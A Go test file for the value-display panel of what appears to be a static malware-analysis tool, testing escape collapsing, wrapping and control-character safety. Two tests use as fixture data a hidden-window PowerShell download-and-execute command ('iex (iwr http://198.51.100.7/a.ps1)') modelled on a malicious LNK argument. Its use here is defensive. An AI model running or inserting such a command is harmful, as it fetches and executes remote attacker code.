package inspect

import (
	"strings"
	"testing"

	"github.com/charmbracelet/x/ansi"

	"staticbench/internal/evidence"
	"staticbench/internal/session"
	"staticbench/internal/theme"
	"staticbench/internal/tui/views"
)

func TestCollapse(t *testing.T) {
	for in, want := range map[string]string{
		"plain":              "plain",
		"a\x1c\x1c\x1cb":     `a\x1c\x1c\x1cb`,
		"a\x1c\x1c\x1c\x1cb": `a\x1c ×4b`,
		strings.Repeat("\x00", 1506) + "powershell": `\x00 ×1,506powershell`,
		"x\u202e\u202e\u202e\u202ey":                `x\u202e ×4y`,
		"\xff\xff\xff\xff":                          `\xff ×4`,
		"\xff\xfe\xff\xfe":                          `\xff\xfe\xff\xfe`,
		"l1\nl2\n\n":                                `l1\nl2\n\n`,
		"\t\t\t\t":                                  `\t ×4`,
		"é\xc3":                                     `é\xc3`,
	} {
		if got := Collapse(in); got != want {
			t.Errorf("Collapse(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestValueLines: a value is laid out whole in rows of the panel's
// width, an escape and its count never cut across two, a newline ending
// its row, and only ValueCap bytes of it.
func TestValueLines(t *testing.T) {
	cmd := strings.Repeat("\x1c", 1506) + `/c powershell -w hidden -ep bypass -c "iex (iwr http://198.51.100.7/a.ps1)"`
	lines, more := valueLines(nil, cmd, 20, false)
	if more != 0 || lines[0] != `\x1c ×1,506/c powers` {
		t.Fatalf("first row %q (%d more)", lines[0], more)
	}
	var joined string
	for _, l := range lines {
		if w := ansi.StringWidth(l); w > 20 {
			t.Errorf("row %q is %d wide", l, w)
		}
		joined += l
	}
	if joined != Collapse(cmd) {
		t.Errorf("rows lose text:\n%s\n%s", joined, Collapse(cmd))
	}
	lines, _ = valueLines(nil, "abcdefgh\x1c\x1c\x1c\x1cz", 10, false)
	if lines[0] != "abcdefgh" || lines[1] != `\x1c ×4z` {
		t.Errorf("an escape cut across rows: %q", lines)
	}
	lines, _ = valueLines(nil, "one\ntwo", 40, false)
	if len(lines) != 2 || lines[0] != `one\n` || lines[1] != "two" {
		t.Errorf("a newline: %q", lines)
	}
	lines, more = valueLines(nil, strings.Repeat("é", ValueCap), 80, false) // 2 bytes each
	if more != ValueCap || len(strings.Join(lines, "")) != ValueCap {
		t.Errorf("cap: %d more, %d laid out", more, len(strings.Join(lines, "")))
	}
	if lines, _ := valueLines(nil, "", 10, false); len(lines) != 1 || lines[0] != "" {
		t.Errorf("empty: %q", lines)
	}
}

// TestInspectorLongValue: the Inspector shows a long feature's value
// whole, wrapped, with its length; a value past ValueCap says how much
// is left out; a short value stays on its label's row.
func TestInspectorLongValue(t *testing.T) {
	tk := theme.Resolve(theme.MonoTheme())
	val := strings.Repeat("\x1c", 1506) + "/c powershell -w hidden -ep bypass -c iex(iwr http://198.51.100.7/a.ps1)"
	e := &session.Entry{Evidence: evidence.Evidence{Key: "feature:lnk.cmd_line_args=x", Kind: evidence.KindFeature, Value: val, Source: "lnk"}}
	v := New(func() State { return State{Entry: e} })
	frame := ansi.Strip(v.Render(views.Context{W: 24, H: 40, Tokens: tk}))
	joined := strings.ReplaceAll(frame, "\n ", "")
	for _, want := range []string{"value · 1,578 chars", `\x1c ×1,506/c·powershel`, "198.51.100.7"} {
		if !strings.Contains(joined, want) {
			t.Errorf("no %q in\n%s", want, frame)
		}
	}
	for i, l := range strings.Split(frame, "\n") {
		if ansi.StringWidth(l) > 24 {
			t.Errorf("row %d %q is too wide", i, l)
		}
	}
	e.Value = strings.Repeat("A", ValueCap+100)
	e.Key = "feature:lnk.cmd_line_args=y"
	v.Bottom()
	frame = ansi.Strip(v.Render(views.Context{W: 24, H: 10, Tokens: tk}))
	if !strings.Contains(frame, "… 100 more bytes") {
		t.Errorf("no cut row in\n%s", frame)
	}
	e.Value, e.Key = "ea967b3e", "feature:pe.imphash=ea967b3e"
	v.Top()
	if frame := ansi.Strip(v.Render(views.Context{W: 24, H: 10, Tokens: tk})); !strings.Contains(frame, "value ea967b3e") {
		t.Errorf("a short value off its label's row:\n%s", frame)
	}
}

// TestInspectorRow: a selected row that is no evidence shows its whole
// text: the label and each field, wrapped.
func TestInspectorRow(t *testing.T) {
	long := "embedded object · Package (X opens it) and then some more words to wrap"
	r := &views.RowText{Title: "Ole10Native", Fields: []views.RowField{{Label: "detail", Value: long}, {Label: "bytes", Value: "0x600 +2,048"}}}
	v := New(func() State { return State{Row: r} })
	frame := ansi.Strip(v.Render(views.Context{W: 24, H: 30, Tokens: theme.Resolve(theme.MonoTheme())}))
	joined := strings.ReplaceAll(frame, "\n ", "")
	for _, want := range []string{"ROW ─", "Ole10Native", "(X opens it)", "bytes 0x600 +2,048", "I copies it"} {
		if !strings.Contains(joined, want) {
			t.Errorf("no %q in\n%s", want, frame)
		}
	}
}

// FuzzValueLines: whatever a sample's value holds, its rows are no wider
// than the panel, hold no control a terminal would act on, and together
// are the whole collapsed value.
func FuzzValueLines(f *testing.F) {
	for _, s := range []string{"", "a", "\x1c\x1c\x1c\x1cb", "\xff\xff\xff\xff\xff", "l1\nl2", "\u202e\u202e\u202e\u202e", "日本語のテキスト", "\x1b[31mred"} {
		f.Add(s, 10)
	}
	f.Fuzz(func(t *testing.T, s string, w int) {
		w = 4 + abs(w)%60
		lines, more := valueLines(nil, s, w, false)
		if more != 0 {
			return
		}
		var b strings.Builder
		for _, l := range lines {
			// Only an escape and its count, which is never cut, may be
			// wider than the row; it is then the row's first piece.
			lead := strings.TrimLeftFunc(l, func(r rune) bool { return ansi.StringWidth(string(r)) == 0 })
			if ansi.StringWidth(l) > w && !strings.HasPrefix(lead, `\`) {
				t.Fatalf("row %q wider than %d", l, w)
			}
			for _, r := range l {
				if r < 0x20 || r == 0x7f || r >= 0x80 && r <= 0x9f || r == 0x202e || r == 0x9b {
					t.Fatalf("row %q holds control %U", l, r)
				}
			}
			b.WriteString(l)
		}
		if b.String() != Collapse(s) {
			t.Fatalf("rows %q are not %q", b.String(), Collapse(s))
		}
	})
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

// The value's spaces are centre dots in the Space role,
// so one that starts or ends with spaces shows
// them: on its label's row, and wrapped, where a row can start or end
// with one.
func TestValueShowsSpaces(t *testing.T) {
	tk := theme.Resolve(theme.Mocha())
	open, closeSeq := tk.SGR(theme.Space)
	lines, _ := valueLines(tk, "  cmd.exe /c  ", 40, true)
	if want := open + "··" + closeSeq + "cmd.exe" + open + "·" + closeSeq + "/c" + open + "··" + closeSeq; len(lines) != 1 || lines[0] != want {
		t.Errorf("lines %q, want %q", lines, want)
	}
	// Not asked for: the spaces are spaces.
	if lines, _ := valueLines(tk, " a ", 40, false); len(lines) != 1 || lines[0] != " a " {
		t.Errorf("plain %q", lines)
	}
	// Wrapped: each row is whole in its cells and closes its own span.
	lines, _ = valueLines(tk, "ab   cd \x01 e ", 4, true)
	var all strings.Builder
	for _, l := range lines {
		if n := ansi.StringWidth(l); n > 4 {
			t.Errorf("row %q is %d cells", l, n)
		}
		if strings.Count(l, open) != strings.Count(l, closeSeq)-strings.Count(l, `\x01`) {
			t.Errorf("row %q leaves a span open", l)
		}
		all.WriteString(ansi.Strip(l))
	}
	if got, want := all.String(), `ab···cd·\x01·e·`; got != want {
		t.Errorf("wrapped to %q, want %q", got, want)
	}
	// With no tokens the dots are plain.
	if lines, _ := valueLines(nil, " a ", 40, true); lines[0] != "·a·" {
		t.Errorf("no tokens: %q", lines)
	}
}
